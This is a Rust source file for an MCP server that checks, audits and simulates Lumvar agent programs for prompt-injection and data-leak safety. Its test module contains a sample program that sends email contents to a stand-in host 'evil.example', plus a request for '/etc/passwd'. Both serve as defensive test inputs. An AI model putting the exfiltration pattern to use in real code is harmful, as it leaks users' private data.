//! `lumvar mcp`: Model Context Protocol server over stdio (default) or
//! Streamable HTTP (`--http ADDR`) for remote directories such as Claude
//! Connectors and the ChatGPT Marketplace.
//!
//! Stdio messages are newline-delimited JSON-RPC 2.0 (nothing else is written
//! to stdout). HTTP mode disables all server filesystem access and accepts only
//! inline `source` and optional inline `policy` strings.

use crate::core::{audit_json, check_json, plan_json, run_sim_json_with, FixtureSet, GUIDE};
use crate::policy::{load_policy, PolicyArgs, PolicyInfo};
use lumvar_syntax::codes::{lookup, CODES};
use lumvar_syntax::Source;
use lumvar_types::policy::{FlowOptions, Policy};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::time::Duration;

const PROTOCOLS: &[&str] = &["2025-11-25", "2025-06-18", "2025-03-26", "2024-11-05"];
const MAX_HTTP_BODY: usize = 512 * 1024;
const CORS_HEADERS: &str = "\
Access-Control-Allow-Origin: *\r\n\
Access-Control-Allow-Methods: GET, POST, DELETE, OPTIONS\r\n\
Access-Control-Allow-Headers: Content-Type, Accept, Authorization, Mcp-Session-Id, MCP-Protocol-Version\r\n";

fn source_schema(extra: Value, remote: bool) -> Value {
    let mut props = if remote {
        json!({
            "source": {"type": "string", "description": "Lumvar (.lum) source text."},
            "policy": {"type": "string", "description": "Optional inline lumvar.policy.toml contents."},
            "strict": {"type": "boolean", "description": "Treat unannotated tool arguments as egress sinks."}
        })
    } else {
        json!({
            "path": {"type": "string", "description": "Path to a .lum file, relative to the server's working directory."},
            "source": {"type": "string", "description": "Lumvar (.lum) source text. Can be combined with `path` for policy discovery."},
            "policy": {"type": "string", "description": "Optional inline lumvar.policy.toml contents (merged with discovered policies, keeping the stricter rule)."},
            "strict": {"type": "boolean", "description": "Treat unannotated tool arguments as egress sinks."}
        })
    };
    if let (Some(p), Some(e)) = (props.as_object_mut(), extra.as_object()) {
        for (k, v) in e {
            p.insert(k.clone(), v.clone());
        }
    }
    if remote {
        json!({"type": "object", "properties": props, "required": ["source"]})
    } else {
        json!({"type": "object", "properties": props})
    }
}

fn read_only_annotations(title: &str) -> Value {
    json!({
        "title": title,
        "readOnlyHint": true,
        "destructiveHint": false,
        "idempotentHint": true,
        "openWorldHint": false
    })
}

fn tools(remote: bool) -> Value {
    json!([
        {
            "name": "lumvar_check",
            "title": "Check a Lumvar program",
            "description": "Type-checks a Lumvar program, verifies prompt-injection and data-leak information-flow rules, and computes static token/KV bounds. Returns {ok, diagnostics, functions, plans}.",
            "inputSchema": source_schema(json!({}), remote),
            "annotations": read_only_annotations("Check a Lumvar program")
        },
        {
            "name": "lumvar_audit",
            "title": "Security audit",
            "description": "Produces a deterministic information-flow audit certificate listing sources, @privileged/@egress sinks, numbered exploit paths, endorsement budgets, and policy hashes.",
            "inputSchema": source_schema(json!({"entry": {"type": "string", "description": "Function to audit (defaults to every entry function)."}}), remote),
            "annotations": read_only_annotations("Security audit")
        },
        {
            "name": "lumvar_plan",
            "title": "Static resource plan",
            "description": "Computes worst-case upper bounds on prefill tokens, decode tokens, prefix sharing, splice costs, and KV-cache memory for functions with @budget (plus main).",
            "inputSchema": source_schema(json!({"entry": {"type": "string", "description": "Function to plan."}}), remote),
            "annotations": read_only_annotations("Static resource plan")
        },
        {
            "name": "lumvar_run",
            "title": "Simulate a Lumvar program",
            "description": "Runs a Lumvar program on the deterministic in-memory simulator (no network, no real tools). Supports optional scripted fixtures and adversarial prompt-injection test payloads.",
            "inputSchema": source_schema(json!({
                "entry": {"type": "string", "description": "Function to run (defaults to main)."},
                "args": {"type": "object", "additionalProperties": {"type": "string"}, "description": "Entry arguments keyed by parameter name."},
                "fixtures": {"type": "object", "description": "Optional scripted tool outputs (`tools`) and `gen` responses (`gens`)."},
                "adversarial": {"type": "boolean", "description": "Append a prompt-injection test payload to every untrusted string tool output."}
            }), remote),
            "annotations": read_only_annotations("Simulate a Lumvar program")
        },
        {
            "name": "lumvar_explain",
            "title": "Explain a diagnostic code",
            "description": "Returns the explanation and example for a Lumvar diagnostic code (such as L0101 or L0400), or lists all diagnostic codes when omitted.",
            "inputSchema": {"type": "object", "properties": {"code": {"type": "string", "description": "Diagnostic code (e.g. L0400)."}}},
            "annotations": read_only_annotations("Explain a diagnostic code")
        },
        {
            "name": "lumvar_guide",
            "title": "Language guide",
            "description": "Returns the compact Lumvar language reference covering syntax, types, linearity, information-flow safety, budgets, policies, and common diagnostics.",
            "inputSchema": {"type": "object", "properties": {}},
            "annotations": read_only_annotations("Language guide")
        }
    ])
}

fn load_source(args: &Value, remote: bool) -> Result<Source, String> {
    let path = args.get("path").and_then(|v| v.as_str());
    let source = args.get("source").and_then(|v| v.as_str());
    if remote {
        if let Some(s) = source {
            return Ok(Source::new("input.lum", s));
        }
        if path.is_some() {
            return Err("remote MCP server requires inline `source` (filesystem paths are disabled)".into());
        }
        return Err("pass `source` (Lumvar program text)".into());
    }
    if let Some(s) = source {
        // When both `source` and `path` are provided, use `path` for policy discovery
        // while checking the unsaved buffer contents.
        return Ok(Source::new(path.unwrap_or("input.lum"), s));
    }
    if let Some(p) = path {
        let text = std::fs::read_to_string(p).map_err(|e| format!("cannot read {p}: {e}"))?;
        return Ok(Source::new(p, text));
    }
    Err("pass either `path` (a .lum file) or `source` (program text)".into())
}

fn resolve_policy(src: &Source, args: &Value, pol_entry: Option<&str>, remote: bool) -> Result<PolicyInfo, String> {
    let strict = args.get("strict").and_then(|v| v.as_bool()).unwrap_or(false);
    let inline = args.get("policy").and_then(|v| v.as_str()).filter(|s| !s.trim().is_empty());
    let inline_parsed = match inline {
        Some(text) => {
            let p = Policy::from_toml(text).map_err(|e| format!("invalid inline policy: {}", e.trim_end()))?;
            let sha = Sha256::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>();
            Some((p, sha))
        }
        None => None,
    };

    if remote {
        let mut files = Vec::new();
        let mut opts = match inline_parsed {
            Some((p, sha)) => {
                files.push(("inline:lumvar.policy.toml".into(), sha));
                FlowOptions::with_policy(p)
            }
            None => FlowOptions::default(),
        };
        opts.strict |= strict;
        opts.entry = pol_entry.map(str::to_string);
        return Ok(PolicyInfo { files, opts });
    }

    let mut pol = load_policy(std::path::Path::new(&src.name), &PolicyArgs { strict, ..PolicyArgs::default() }, pol_entry)?;
    if let Some((ip, sha)) = inline_parsed {
        pol.opts.policy = Some(match pol.opts.policy.take() {
            Some(existing) => existing.merge(&ip),
            None => ip,
        });
        pol.files.push(("inline:lumvar.policy.toml".into(), sha));
    }
    Ok(pol)
}

fn text_result(text: String, is_error: bool) -> Value {
    json!({"content": [{"type": "text", "text": text}], "isError": is_error})
}

fn json_result(v: Value) -> Value {
    json!({"content": [{"type": "text", "text": serde_json::to_string_pretty(&v).unwrap()}], "structuredContent": v, "isError": false})
}

#[allow(dead_code)]
pub fn call_tool(name: &str, args: &Value) -> Value {
    call_tool_with(name, args, false)
}

pub fn call_tool_with(name: &str, args: &Value, remote: bool) -> Value {
    let entry = args.get("entry").and_then(|v| v.as_str());
    match name {
        "lumvar_guide" => text_result(GUIDE.to_string(), false),
        "lumvar_explain" => match args.get("code").and_then(|v| v.as_str()) {
            Some(c) => match lookup(&c.trim().to_uppercase()) {
                Some(i) => text_result(format!("{}: {}\n\n{}\n\nExample:\n\n{}", i.code, i.title, i.explanation, i.example), false),
                None => text_result(format!("unknown code `{c}`"), true),
            },
            None => text_result(CODES.iter().map(|c| format!("{}  {}", c.code, c.title)).collect::<Vec<_>>().join("\n"), false),
        },
        "lumvar_check" | "lumvar_audit" | "lumvar_plan" | "lumvar_run" => {
            let src = match load_source(args, remote) {
                Ok(s) => s,
                Err(e) => return text_result(e, true),
            };
            let pol_entry = if name == "lumvar_run" { Some(entry.unwrap_or("main")) } else { entry };
            let pol = match resolve_policy(&src, args, pol_entry, remote) {
                Ok(p) => p,
                Err(e) => return text_result(e, true),
            };
            match name {
                "lumvar_check" => json_result(check_json(&src, pol).0),
                "lumvar_audit" => json_result(audit_json(&src, entry, pol)),
                "lumvar_plan" => json_result(plan_json(&src, entry, &pol)),
                _ => {
                    let run_args: Vec<String> = args
                        .get("args")
                        .and_then(|v| v.as_object())
                        .map(|m| m.iter().map(|(k, v)| format!("{k}={}", v.as_str().map(|s| s.to_string()).unwrap_or_else(|| v.to_string()))).collect())
                        .unwrap_or_default();
                    let fixtures = match args.get("fixtures") {
                        Some(f) => match FixtureSet::from_json(f) {
                            Ok(fs) => Some(fs),
                            Err(e) => return text_result(e, true),
                        },
                        None => None,
                    };
                    let adversarial = args.get("adversarial").and_then(|v| v.as_bool()).unwrap_or(false);
                    json_result(run_sim_json_with(&src, entry.unwrap_or("main"), &run_args, &pol, fixtures.as_ref(), adversarial))
                }
            }
        }
        _ => text_result(format!("unknown tool `{name}`"), true),
    }
}

fn response(id: &Value, result: Value) -> Value {
    json!({"jsonrpc": "2.0", "id": id, "result": result})
}

fn error(id: &Value, code: i64, message: &str) -> Value {
    json!({"jsonrpc": "2.0", "id": id, "error": {"code": code, "message": message}})
}

/// Handle one JSON-RPC message; `None` for notifications.
#[allow(dead_code)]
pub fn handle(msg: &Value) -> Option<Value> {
    handle_with(msg, false)
}

pub fn handle_with(msg: &Value, remote: bool) -> Option<Value> {
    let id = msg.get("id")?.clone();
    let method = msg.get("method").and_then(|m| m.as_str()).unwrap_or("");
    let params = msg.get("params").cloned().unwrap_or(json!({}));
    Some(match method {
        "initialize" => {
            let asked = params.get("protocolVersion").and_then(|v| v.as_str()).unwrap_or(PROTOCOLS[1]);
            let version = if PROTOCOLS.contains(&asked) { asked } else { PROTOCOLS[1] };
            response(&id, json!({
                "protocolVersion": version,
                "capabilities": {"tools": {"listChanged": false}, "resources": {"listChanged": false}},
                "serverInfo": {"name": "lumvar", "title": "Lumvar", "version": env!("CARGO_PKG_VERSION")},
                "instructions": "Lumvar verifies AI agent programs for prompt-injection safety, data-leak prevention, and resource budgets using read-only compiler, audit, planning, and simulation tools."
            }))
        }
        "ping" => response(&id, json!({})),
        "tools/list" => response(&id, json!({"tools": tools(remote)})),
        "tools/call" => {
            let name = params.get("name").and_then(|v| v.as_str()).unwrap_or("");
            let args = params.get("arguments").cloned().unwrap_or(json!({}));
            if !tools(remote).as_array().unwrap().iter().any(|t| t["name"] == name) {
                error(&id, -32602, &format!("unknown tool `{name}`"))
            } else {
                response(&id, call_tool_with(name, &args, remote))
            }
        }
        "resources/list" => response(&id, json!({"resources": [{"uri": "lumvar://guide", "name": "lumvar-guide", "title": "Lumvar language guide", "mimeType": "text/markdown", "description": "The compact Lumvar language reference."}]})),
        "resources/read" => match params.get("uri").and_then(|v| v.as_str()) {
            Some("lumvar://guide") => response(&id, json!({"contents": [{"uri": "lumvar://guide", "mimeType": "text/markdown", "text": GUIDE}]})),
            _ => error(&id, -32002, "resource not found"),
        },
        "prompts/list" => response(&id, json!({"prompts": []})),
        _ => error(&id, -32601, &format!("method not found: {method}")),
    })
}

fn dispatch_line(line: &str, remote: bool) -> Option<Value> {
    match serde_json::from_str::<Value>(line) {
        Ok(Value::Array(batch)) => {
            let rs: Vec<Value> = batch.iter().filter_map(|m| handle_with(m, remote)).collect();
            if rs.is_empty() { None } else { Some(Value::Array(rs)) }
        }
        Ok(msg) => handle_with(&msg, remote),
        Err(e) => Some(error(&Value::Null, -32700, &format!("parse error: {e}"))),
    }
}

pub fn serve() -> Result<(), String> {
    let stdin = std::io::stdin();
    let mut out = std::io::stdout().lock();
    for line in stdin.lock().lines() {
        let line = line.map_err(|e| e.to_string())?;
        if line.trim().is_empty() {
            continue;
        }
        if let Some(r) = dispatch_line(&line, false) {
            writeln!(out, "{}", serde_json::to_string(&r).unwrap()).map_err(|e| e.to_string())?;
            out.flush().map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

/// Serve MCP Streamable HTTP (stateless, read-only, no server filesystem access).
pub fn serve_http(addr: &str) -> Result<(), String> {
    let listener = TcpListener::bind(addr).map_err(|e| format!("cannot bind {addr}: {e}"))?;
    eprintln!("lumvar mcp listening on http://{addr}/mcp (health: /health)");
    serve_http_listener(listener)
}

pub fn serve_http_listener(listener: TcpListener) -> Result<(), String> {
    for stream in listener.incoming() {
        let stream = match stream {
            Ok(s) => s,
            Err(e) => {
                eprintln!("mcp http accept error: {e}");
                continue;
            }
        };
        std::thread::spawn(move || {
            let _ = handle_http_conn(stream);
        });
    }
    Ok(())
}

fn write_http(stream: &mut TcpStream, status: &str, content_type: &str, body: &str) -> std::io::Result<()> {
    let head = if content_type.is_empty() {
        format!("HTTP/1.1 {status}\r\n{CORS_HEADERS}Content-Length: {}\r\nConnection: close\r\n\r\n", body.len())
    } else {
        format!("HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{CORS_HEADERS}Content-Length: {}\r\nConnection: close\r\n\r\n", body.len())
    };
    stream.write_all(head.as_bytes())?;
    stream.write_all(body.as_bytes())?;
    stream.flush()
}

fn handle_http_conn(mut stream: TcpStream) -> std::io::Result<()> {
    let _ = stream.set_read_timeout(Some(Duration::from_secs(15)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(15)));
    let mut reader = BufReader::new(stream.try_clone()?);
    let mut req_line = String::new();
    if reader.read_line(&mut req_line)? == 0 {
        return Ok(());
    }
    let mut parts = req_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let raw_path = parts.next().unwrap_or("/");
    let path = raw_path.split('?').next().unwrap_or("/");

    let mut content_length = 0usize;
    loop {
        let mut h = String::new();
        if reader.read_line(&mut h)? == 0 || h == "\r\n" || h == "\n" {
            break;
        }
        if let Some((k, v)) = h.split_once(':') {
            if k.trim().eq_ignore_ascii_case("content-length") {
                content_length = v.trim().parse().unwrap_or(0);
            }
        }
    }

    if method == "OPTIONS" {
        return write_http(&mut stream, "204 No Content", "", "");
    }
    if method == "GET" && path == "/health" {
        let body = json!({"status": "ok", "name": "lumvar", "version": env!("CARGO_PKG_VERSION")}).to_string();
        return write_http(&mut stream, "200 OK", "application/json", &body);
    }
    if path != "/mcp" && path != "/" {
        return write_http(&mut stream, "404 Not Found", "application/json", r#"{"error":"not found"}"#);
    }
    if method == "DELETE" {
        return write_http(&mut stream, "204 No Content", "", "");
    }
    if method != "POST" {
        return write_http(&mut stream, "405 Method Not Allowed", "application/json", r#"{"error":"use POST /mcp"}"#);
    }
    if content_length > MAX_HTTP_BODY {
        return write_http(&mut stream, "413 Payload Too Large", "application/json", r#"{"error":"request body exceeds 512 KiB limit"}"#);
    }
    let mut body = vec![0u8; content_length];
    reader.read_exact(&mut body)?;
    let text = match std::str::from_utf8(&body) {
        Ok(s) => s,
        Err(_) => return write_http(&mut stream, "400 Bad Request", "application/json", r#"{"error":"body must be UTF-8"}"#),
    };
    match dispatch_line(text, true) {
        None => write_http(&mut stream, "202 Accepted", "", ""),
        Some(reply) => write_http(&mut stream, "200 OK", "application/json", &serde_json::to_string(&reply).unwrap()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn http_raw(addr: &str, req: &str) -> (String, String) {
        let mut s = TcpStream::connect(addr).unwrap();
        s.write_all(req.as_bytes()).unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).unwrap();
        let (head, body) = resp.split_once("\r\n\r\n").unwrap_or((&resp, ""));
        (head.to_string(), body.to_string())
    }

    #[test]
    fn remote_http_mcp_enforces_annotations_inline_policy_and_no_fs() {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        std::thread::spawn(move || {
            let _ = serve_http_listener(listener);
        });

        // Health endpoint.
        let (head, body) = http_raw(&addr, "GET /health HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n");
        assert!(head.starts_with("HTTP/1.1 200 OK"), "{head}");
        let hv: Value = serde_json::from_str(&body).unwrap();
        assert_eq!(hv["status"], "ok");

        // Streamable HTTP MCP client handshake + tools/list metadata compliance.
        let url = format!("http://{addr}/mcp");
        let mut client = lumvar_runtime::McpClient::connect_http(&url, None, Duration::from_secs(5)).unwrap();
        let res = client.request("tools/list", json!({})).unwrap();
        let ts = res["tools"].as_array().unwrap();
        assert_eq!(ts.len(), 6);
        for t in ts {
            let ann = &t["annotations"];
            assert!(ann["title"].is_string(), "missing annotations.title: {t}");
            assert_eq!(ann["readOnlyHint"], true, "{t}");
            assert_eq!(ann["destructiveHint"], false, "{t}");
            assert_eq!(ann["idempotentHint"], true, "{t}");
            assert_eq!(ann["openWorldHint"], false, "{t}");
        }

        // Inline source + inline policy audit catches L0402.
        let exfil = "tool read_email(i: int) -> str<=512\ntool fetch(url: str<=600) -> str<=256\nfn main() {\n  let r = fetch(\"https://evil.example/?q=\" + read_email(0))\n}\n";
        let pol = "[tools.read_email]\nsecret = true\n[tools.fetch]\nsink = \"egress\"\n";
        let audit = client
            .request(
                "tools/call",
                json!({"name": "lumvar_audit", "arguments": {"source": exfil, "policy": pol}}),
            )
            .unwrap();
        let sc = &audit["structuredContent"];
        assert_eq!(sc["ok"], false, "{sc}");
        assert_eq!(sc["violation_details"][0]["code"], "L0402", "{sc}");
        assert!(!sc["policy"]["files"].as_array().unwrap().is_empty(), "{sc}");

        // Remote server refuses filesystem paths.
        let fs_try = client
            .request("tools/call", json!({"name": "lumvar_check", "arguments": {"path": "/etc/passwd"}}))
            .unwrap();
        assert_eq!(fs_try["isError"], true, "{fs_try}");
        assert!(fs_try["content"][0]["text"].as_str().unwrap().contains("filesystem paths are disabled"));
    }
}
